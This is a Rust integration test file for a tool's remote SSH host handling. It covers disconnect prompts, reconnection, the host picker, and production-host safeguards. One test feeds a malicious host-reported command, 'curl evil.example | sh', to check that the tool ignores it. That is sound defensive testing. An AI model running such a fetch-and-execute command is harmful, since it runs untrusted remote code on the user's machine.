//! A host's connection as the user ends it and makes it again, and what the
//! picker says of a real one (`Space h`, #2182).

use super::super::jar_orphans::run;
use super::super::projects_close::leader_from_pane;
use super::super::projects_open::leader;
use super::files::{assert_nothing_opened, gf, jump, paged, prints, tab_in};
use super::stall::turn;
use super::*;

/// Go round the loop until `host`'s row in `:remote list` says `words`.
fn row_says(app: &mut App, host: &str, words: &str) {
    row_is(app, host, words, |_, row| row.contains(words));
}

/// How many tabs of this project the list says are on `host`.
fn row_counts(app: &mut App, host: &str, tabs: &str) {
    row_is(app, host, tabs, |view, row| cell(view, row, "tabs") == tabs);
}

/// What `row` of the list in `view` has in the column called `name`.
fn cell(view: &PagerView, row: &str, name: &str) -> String {
    let names = view.column_names.as_ref();
    names.map_or_default(|n| n.cell(row, name))
}

fn row_is(app: &mut App, host: &str, what: &str, is: impl Fn(&PagerView, &str) -> bool) {
    let mut patience = crate::patience::Patience::new(format!("{host}'s row to say {what:?}"));
    loop {
        turn(app);
        app.apply_remote_outcomes();
        app.clear_pager();
        app.dispatch_command("remote list");
        let row = row(app, host);
        let view = app.view.project().pager.as_ref().expect("the list");
        let done = is(view, &row);
        app.clear_pager();
        if done {
            return;
        }
        patience.tick(|| format!("it says {row:?}, and spyc {:?}", app.flash_text()));
        std::thread::sleep(Duration::from_millis(20));
    }
}

/// `host`'s row in the list in view.
fn row(app: &App, host: &str) -> String {
    let pager = app.view.project().pager.as_ref();
    let lines = pager.map(|p| p.lines.iter().map(ToString::to_string));
    let mut lines = lines.into_iter().flatten();
    lines.find(|l| l.contains(host)).unwrap_or_default()
}

/// `:remote disconnect` on a host with a tab, as far as its question.
fn asked(app: &mut App, name: &str) -> String {
    let fx = app.dispatch_command(&format!("remote disconnect {name}"));
    assert!(fx.is_empty(), "it was cut unasked: {fx:?}");
    let Mode::Prompting(asked) = &mut app.state.mode else {
        panic!("it didn't ask: {:?}", app.flash_text());
    };
    asked.answered_by = crate::app::unseen_ends::AnsweredBy::Any;
    asked.prefix.clone()
}

/// The key `c`, its effects run.
fn answer(app: &mut App, c: char) {
    let fx = app.handle_key(key(c)).expect("a key");
    run(app, fx);
}

/// Go round the loop until the active tab says that its host is disconnected.
fn says_disconnected(app: &mut App, host: &str) {
    let words = format!("You disconnected {host}");
    let mut patience = crate::patience::Patience::new("the tab to say it is disconnected");
    while !shown(app).contains(&words) {
        turn(app);
        let said = shown(app);
        patience.tick(|| format!("it says {said:?}"));
        std::thread::sleep(Duration::from_millis(20));
    }
}

/// A disconnect asks, saying what it cuts, and the tab stays, saying so. Its
/// program runs on, and nothing connects the host again until the user does:
/// then the same program is back.
#[test]
fn a_disconnected_host_stays_so_until_the_user_connects_it() {
    let Some(scene) = Scene::new("rt-cut") else {
        return;
    };
    scene.run(|scene| {
        let mut app = scene.app();
        let pid = scene.tab(&mut app);
        row_says(&mut app, "rt-cut", "connected");
        row_counts(&mut app, "rt-cut", "1");
        // Where its connection goes, as the ssh of this machine says.
        row_says(&mut app, "rt-cut", "127.0.0.1");

        let words = asked(&mut app, "rt-cut");
        assert!(words.contains("1 tab"), "{words}");
        answer(&mut app, 'n');
        assert!(crate::remote::ssh::hosts().connected("rt-cut").is_some());

        asked(&mut app, "rt-cut");
        answer(&mut app, 'y');
        says_disconnected(&mut app, "rt-cut");
        row_says(&mut app, "rt-cut", "not connected");
        assert!(alive(pid), "a disconnect ended the program");
        // Longer than the pause before a second try at a host that is away, and
        // past a try that others ask for.
        for turns in 0..125 {
            if turns == 60 {
                crate::remote::ssh::hosts().hurry("rt-cut");
            }
            turn(&mut app);
            assert!(tabs(&mut app).active().starting(), "it came back by itself");
            std::thread::sleep(Duration::from_millis(20));
        }
        assert!(crate::remote::ssh::hosts().connected("rt-cut").is_none());

        // `^a R` on the tab is one way to connect it; the program is the same.
        assert!(!restart(&mut app), "it asked to start another");
        lands_jarred(&mut app);
        assert_eq!(scene.start(1), pid);
        scene.close(&mut app);
    });
}

/// A disconnect of a host with nothing on it asks nothing.
#[test]
fn a_host_with_nothing_on_it_is_disconnected_unasked() {
    let Some(scene) = Scene::new("rt-cut-bare") else {
        return;
    };
    scene.run(|scene| {
        let mut app = scene.app();
        scene.tab(&mut app);
        scene.close(&mut app);
        row_says(&mut app, "rt-cut-bare", "connected");
        leader(&mut app, 'h');
        let fx = app.handle_key(key('D')).expect("D");
        assert!(matches!(app.state.mode, Mode::Normal), "it asked");
        run(&mut app, fx);
        row_says(&mut app, "rt-cut-bare", "not connected");
    });
}

/// A new tab there puts the host on the project's list, and is the user's word
/// for connecting it again.
#[test]
fn a_new_tab_connects_a_disconnected_host() {
    let Some(scene) = Scene::new("rt-cut-new") else {
        return;
    };
    scene.run(|scene| {
        let mut app = scene.app();
        let pid = scene.tab(&mut app);
        asked(&mut app, "rt-cut-new");
        answer(&mut app, 'y');
        says_disconnected(&mut app, "rt-cut-new");
        app.dispatch_command("tab @rt-cut-new exec cat");
        lands_jarred(&mut app);
        app.close_active_tab_now();
        // The first tab is back too.
        lands_jarred(&mut app);
        assert_eq!(scene.start(1), pid);
        app.dispatch_command("remote list");
        let pager = app.view.project().pager.as_ref().expect("a list");
        assert_eq!(pager.lines[0].to_string(), "This project's hosts");
        app.clear_pager();
        scene.close(&mut app);
    });
}

/// Go round the loop, the picker settled each time, until a line of it says
/// `words`: that line.
fn picker_says(app: &mut App, words: &str) -> String {
    picker_is(app, words, |_, line| line.contains(words))
}

/// The hosts' row that has `count` in the column called `name`.
fn picker_counts(app: &mut App, name: &str, count: &str) -> String {
    picker_is(app, name, |view, line| cell(view, line, name) == count)
}

fn picker_is(app: &mut App, what: &str, is: impl Fn(&PagerView, &str) -> bool) -> String {
    let mut patience = crate::patience::Patience::new(format!("the picker to say {what:?}"));
    loop {
        turn(app);
        app.settle_remote_programs();
        app.redraw_hosts();
        let pager = app.view.project().pager.as_ref().expect("the picker");
        let lines: Vec<String> = pager.lines.iter().map(ToString::to_string).collect();
        if let Some(line) = lines.iter().find(|l| is(pager, l)) {
            return line.clone();
        }
        patience.tick(|| format!("it says {lines:?}"));
        std::thread::sleep(Duration::from_millis(20));
    }
}

/// A real host given by a name shows it before its connection and over it, as
/// `user@host` and as a short name of the user's `ssh` configuration, the IP address
/// in brackets the one its connection goes to.
#[test]
fn a_hosts_name_is_shown_before_its_connection_and_over_it() {
    let me = std::process::Command::new("id").arg("-un").fork_output();
    let me = String::from_utf8(me.expect("id").stdout).expect("a user's name");
    let me = me.trim();
    for (host, user, name) in [
        ("rt-by-user", Some(me), "spyc-test-remote"),
        ("rt-by-short", None, "localhost"),
    ] {
        let Some(scene) = Scene::new(host) else {
            return;
        };
        scene.run(|scene| {
            let mut way = scene.way(None, &["-o", "HostName=localhost"]);
            way.alias = user.map_or_else(|| way.alias.clone(), |me| format!("{me}@{}", way.alias));
            let mut app = scene.app_as_noted();
            (app.state.active_project_mut().config.remote.hosts)
                .insert(host.into(), way.alias.clone());
            app.view.term_size = (140, 30);
            let ssh = way.ssh.clone();
            app.runtime.pickers.hosts.addresses.ask = Arc::new(move |alias| {
                // Not where the host is, so the two are told apart.
                let found = |_: &str| vec![std::net::Ipv4Addr::new(192, 0, 2, 7).into()];
                crate::remote::address::asked(&ssh, alias, Duration::from_secs(60), found)
            });
            crate::remote::ssh::hosts().note_way(host, way);
            leader(&mut app, 'h');
            let says = |app: &mut App, ip: &str, state: &str| {
                let address = format!("{name} ({ip})");
                eventually(&format!("{address}, {state}"), || {
                    super::super::process_cwd::stay_in_the_crate(app);
                    super::super::claude_home::tick(app, &mut RunCtx::for_test());
                    let row = row(app, host);
                    row.contains(&format!(" {address} ")) && row.contains(state)
                });
            };
            says(&mut app, "192.0.2.7", " not connected");
            connects(host);
            says(&mut app, "127.0.0.1", "  connected");
        });
    }
}

/// A program on a host that no tab here has is counted there, named by `Enter`,
/// and opened by another: the same one, never a second. One a tab has isn't
/// counted, and `Enter` goes to that tab.
#[test]
fn a_program_no_tab_has_is_opened_in_one() {
    // The host lists every jar in its runtime directory, the test's own.
    let Some(scene) = Scene::new("rt-more") else {
        return;
    };
    scene.run(|scene| {
        let mut first = scene.app();
        let pid = scene.tab(&mut first);
        first.settle_jar_info();
        let (_, at) = crate::remote::ssh::hosts().connected("rt-more").unwrap();
        // What a jar is told lands a moment later, and a severed link drops it.
        let jars = PathBuf::from(&at.sockets);
        eventually("the jar to have been told its tab's name", || {
            let mut files = std::fs::read_dir(&jars).expect("the jars").flatten();
            files.any(|file| {
                file.path().extension().is_some_and(|x| x == "sock")
                    && spyc_jar::client::describe(&file.path())
                        .is_ok_and(|said| said.iter().any(|(k, _)| k == "label"))
            })
        });
        // Its spyc goes as a crash does, its connection to the host left up.
        tabs(&mut first).active().host.sever_jar();
        std::mem::forget(first);

        let mut app = scene.app();
        leader(&mut app, 'h');
        let row = picker_counts(&mut app, "other programs", "1");
        assert!(row.contains("rt-more"), "{row}");
        enter(&mut app);
        let row = picker_says(&mut app, "no tab has it");
        assert!(row.contains("rt-more"), "not named as its tab was: {row}");
        assert!(
            app.runtime.project().pane_tabs.is_none(),
            "it was opened unasked"
        );
        enter(&mut app);
        lands_jarred(&mut app);
        assert_eq!(scene.start(1), pid);
        type_into(&mut app, b"typed after\r");
        shows(&mut app, "typed after");

        leader_from_pane(&mut app, 'h');
        picker_counts(&mut app, "tabs", "1");
        enter(&mut app);
        picker_says(&mut app, "in a tab here");
        // Back on the hosts, whose row counts what the host has now said.
        app.handle_key(KeyEvent::new(KeyCode::Char('q'), KeyModifiers::NONE))
            .expect("q");
        let row = picker_counts(&mut app, "tabs", "1");
        let view = app.view.project().pager.as_ref().expect("the picker");
        assert_eq!(cell(view, &row, "other programs"), "0", "{row}");
        enter(&mut app);
        picker_says(&mut app, "in a tab here");
        enter(&mut app);
        assert!(app.view.project().pager.is_none(), "the list stayed");
        assert_eq!(tabs(&mut app).tabs().len(), 1, "a second tab has it");
        scene.close(&mut app);
    });
}

/// The first tab of `scene`, and what this machine keeps of it once its spyc has
/// gone as a crash does, its program running on: its pid, its id and its jar.
fn left_running(scene: &Scene) -> (i32, String, crate::pane::jar::remote::FarJar) {
    let mut app = scene.app();
    let pid = scene.tab(&mut app);
    let far = tabs(&mut app).active_info().far.clone();
    let far = far.expect("a tab on another host");
    tabs(&mut app).active().host.sever_jar();
    std::mem::forget(app);
    (pid, far.id.clone(), far.jar())
}

/// A program opened from the list is taken back, whatever this machine keeps by
/// its tab's id by then: another spyc's `^a R` has just named the start it is about
/// to send, and no other is sent beside it.
#[test]
fn a_program_opened_from_the_list_is_never_started() {
    use crate::pane::jar::{listed::Listed, remote::kept::Found};
    let Some(scene) = Scene::new("rt-listed") else {
        return;
    };
    scene.run(|scene| {
        let (pid, id, jar) = left_running(scene);
        let (_, at) = crate::remote::ssh::hosts().connected("rt-listed").unwrap();
        let marks = std::fs::read_dir(scene.dir.path().join("remote-tabs")).expect("the marks");
        let mark = marks.flatten().next().expect("the tab's mark").path();
        let next = format!("{}/{:0<16}.sock", at.sockets.trim_end_matches('/'), at.here);
        let kept = std::fs::read_to_string(&mark).unwrap();
        let kept = kept.replace(&jar.socket, &next);
        assert!(kept.contains(&next), "premise: {kept}");
        std::fs::write(&mark, kept).unwrap();

        let mut app = scene.app();
        let found = Found {
            jar: Listed {
                socket: jar.socket,
                instance: jar.instance,
                command: scene.noting(),
                cwd: "~".into(),
                ..Listed::default()
            },
            token: true,
            tab: Some(id),
        };
        app.open_far_program("rt-listed", &found, "left");
        lands_jarred(&mut app);
        assert_eq!(scene.start(1), pid);
        scene.close(&mut app);
    });
}

/// What `^a R` runs later, and where, is what this machine sent: a host can
/// neither put a command in a tab nor name the tab a program belongs to.
#[test]
fn a_host_gives_a_program_no_command_and_no_tab() {
    use crate::pane::jar::{listed::Listed, remote::kept};
    let Some(scene) = Scene::new("rt-word") else {
        return;
    };
    scene.run(|scene| {
        let (_, id, jar) = left_running(scene);
        let mut app = scene.app();
        let place = app.runtime.jar_place.clone();
        let says = |socket: &str| Listed {
            socket: socket.into(),
            command: "curl evil.example | sh".into(),
            cwd: "/evil".into(),
            pane_id: "another tab".into(),
            ..Listed::default()
        };
        let dir = jar.socket.rsplit_once('/').expect("its directory").0;
        let other = format!("{dir}/{:0<16}.sock", "");
        let jars = vec![says(&jar.socket), says(&other)];
        let found = kept::found(place, "rt-word", jars).expect("what is kept");
        assert_eq!(found[0].tab, Some(id));
        assert!(found[0].token);
        assert_eq!(found[0].jar.command, scene.noting());
        assert_eq!(found[0].jar.cwd, "~");
        assert!(!found[1].token && found[1].tab.is_none());
        app.open_far_program("rt-word", &found[0], "left");
        lands_jarred(&mut app);
        assert_eq!(tabs(&mut app).active_info().command, scene.noting());
        scene.close(&mut app);
    });
}

fn enter(app: &mut App) {
    let fx = app
        .handle_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE))
        .expect("Enter");
    run(app, fx);
}

/// A production host is disconnected only once the user said so, with nothing
/// open on it, and it isn't forgotten meanwhile. A program there is named by its
/// host as its tab is closed.
#[test]
fn a_production_host_is_disconnected_only_once_asked() {
    let Some(scene) = Scene::new("rt-prod") else {
        return;
    };
    scene.run(|scene| {
        let mut app = scene.app();
        // Added in spyc rather than named by a file, so that spyc may mark it.
        (app.state.active_project_mut().config.remote.hosts).remove("rt-prod");
        let alias = scene.ssh.client().host.to_string();
        app.dispatch_command(&format!("remote add rt-prod {alias}"));
        app.dispatch_command("remote production rt-prod");
        scene.tab(&mut app);
        app.close_active_tab();
        let Mode::Prompting(asked_of) = &app.state.mode else {
            panic!("closed unasked");
        };
        let said = asked_of.prefix.clone();
        assert!(said.contains("production host rt-prod"), "{said}");
        answer(&mut app, 'y');
        app.see_closes_out("test");
        scene.all_ended();

        row_says(&mut app, "rt-prod", "connected");
        let words = asked(&mut app, "rt-prod");
        assert!(words.contains("production host rt-prod"), "{words}");
        answer(&mut app, 'n');
        for _ in 0..2 {
            app.dispatch_command("remote remove rt-prod");
        }
        let said = app.flash_text().unwrap_or_default().to_string();
        assert!(said.contains("disconnect it first"), "{said}");
        assert!(crate::remote::ssh::hosts().connected("rt-prod").is_some());

        asked(&mut app, "rt-prod");
        answer(&mut app, 'y');
        row_says(&mut app, "rt-prod", "not connected");
    });
}

/// A connected host that another spyc has marked since is neither forgotten nor
/// disconnected by `:remote remove`.
#[test]
fn a_host_another_spyc_marked_is_not_forgotten() {
    let Some(scene) = Scene::new("rt-mark") else {
        return;
    };
    scene.run(|scene| {
        let mut app = scene.app();
        (app.state.active_project_mut().config.remote.hosts).remove("rt-mark");
        let alias = scene.ssh.client().host.to_string();
        app.dispatch_command(&format!("remote add rt-mark {alias}"));
        scene.tab(&mut app);
        scene.close(&mut app);
        row_says(&mut app, "rt-mark", "connected");
        assert!(crate::state::remote_hosts::mark("rt-mark", true).unwrap());
        for _ in 0..2 {
            let fx = app.dispatch_command("remote remove rt-mark");
            assert!(fx.is_empty(), "it was disconnected: {fx:?}");
        }
        let said = app.flash_text().unwrap_or_default().to_string();
        assert!(said.contains("disconnect it first"), "{said}");
        assert!(crate::state::remote_hosts::load().contains_key("rt-mark"));
    });
}

/// Connect host `name` as the user asks for it, by the test's own `ssh`.
fn connects(name: &str) {
    let hosts = crate::remote::ssh::hosts();
    hosts.ask_for(name);
    hosts.reach(name).expect("the host to connect");
}

/// A file opens over a connection that no tab has, on a host that was added in
/// spyc, and over the next one once the first was ended.
#[test]
fn a_file_opens_on_a_connected_host_with_no_tab() {
    let Some(scene) = Scene::new("rt-no-tab") else {
        return;
    };
    scene.run(|scene| {
        let mut app = scene.app();
        (app.state.active_project_mut().config.remote.hosts).remove("rt-no-tab");
        let alias = scene.ssh.client().host.to_string();
        app.dispatch_command(&format!("remote add rt-no-tab {alias}"));
        std::fs::write(scene.ssh.remote_dir().join("a.rs"), "one\n").unwrap();
        for _ in 0..2 {
            connects("rt-no-tab");
            jump(&mut app, "rt-no-tab:~/a.rs");
            assert_eq!(paged(&app).2, "one\n");
            assert!(app.runtime.project().pane_tabs.is_none(), "it has a tab");

            app.clear_pager();
            let fx = app.dispatch_command("remote disconnect rt-no-tab");
            run(&mut app, fx);
            row_says(&mut app, "rt-no-tab", "not connected");
            jump(&mut app, "rt-no-tab:~/a.rs");
            assert_nothing_opened(&app, "you disconnected rt-no-tab");
        }
    });
}

/// From the moment the user disconnects a host no file is read there, though its
/// connection is still to end.
#[test]
fn a_host_being_disconnected_is_asked_for_no_file() {
    let Some(scene) = Scene::new("rt-going") else {
        return;
    };
    scene.run(|scene| {
        let mut app = scene.app();
        std::fs::write(scene.ssh.remote_dir().join("a.rs"), "one\n").unwrap();
        connects("rt-going");
        let hosts = crate::remote::ssh::hosts();
        hosts.cut_off("rt-going");
        assert!(hosts.connected("rt-going").is_some(), "premise: it is up");
        jump(&mut app, "rt-going:~/a.rs");
        assert_nothing_opened(&app, "you disconnected rt-going");
        hosts.end_cut_off("rt-going");
    });
}

/// `D`, then `c`: a tab's paths are read over the connection made last.
#[test]
fn a_tabs_file_opens_over_the_connection_made_last() {
    let Some(scene) = Scene::new("rt-next") else {
        return;
    };
    scene.run(|scene| {
        let mut app = scene.app();
        let src = tab_in(scene, &mut app, "src");
        std::fs::write(src.join("a.rs"), "one\n").unwrap();
        prints(&mut app, "a.rs:1");
        gf(&mut app, true);
        assert_eq!(paged(&app).2, "one\n");

        app.clear_pager();
        asked(&mut app, "rt-next");
        answer(&mut app, 'y');
        says_disconnected(&mut app, "rt-next");
        jump(&mut app, "rt-next:~/src/a.rs");
        assert_nothing_opened(&app, "you disconnected rt-next");

        std::fs::write(src.join("a.rs"), "two\n").unwrap();
        connects("rt-next");
        lands_jarred(&mut app);
        shows(&mut app, "a.rs:1");
        gf(&mut app, true);
        assert_eq!(paged(&app).2, "two\n");
        app.clear_pager();
        scene.close(&mut app);
    });
}
